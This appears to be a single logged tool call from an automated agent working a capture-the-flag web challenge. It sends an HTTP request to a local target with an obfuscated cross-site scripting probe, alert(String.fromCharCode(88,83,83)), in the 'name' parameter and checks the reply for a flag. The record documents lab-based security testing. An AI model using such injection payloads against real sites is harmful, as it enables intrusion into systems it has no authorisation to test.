# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, if response differs from TypeError baseline (e.g. success image or flag) then user code executes; if same TypeError then user code never runs","directly_call_identifier":"alert_fromcharcode_untested","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"FLAG","method":"GET","query-params":"name=alert(String.fromCharCode(88,83,83))","redirect-times":3,"show-request":"no","timeout":15,"url":"http://127.0.0.1:32801/page"}}
```

